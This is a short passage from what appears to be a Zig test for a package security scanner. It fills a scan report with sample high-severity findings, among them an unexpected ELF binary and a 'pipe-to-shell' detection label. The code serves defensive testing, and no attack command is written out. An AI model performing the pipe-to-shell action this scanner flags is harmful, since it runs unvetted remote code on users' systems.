            try p.serializeInto(&w.writer, a);
            var rep = ScanReport.init(a);
            defer rep.deinit();
            try rep.addFindingWithKind(.high, "bin/x", 0, "unexpected-native-binary", "elf", false);
            try rep.addTextFinding(.high, "src/x.zig", 1, "pipe-to-shell", "sample");
        }
    }.check, .{root_map});
    try std.testing.expect(runs >= 2);
}
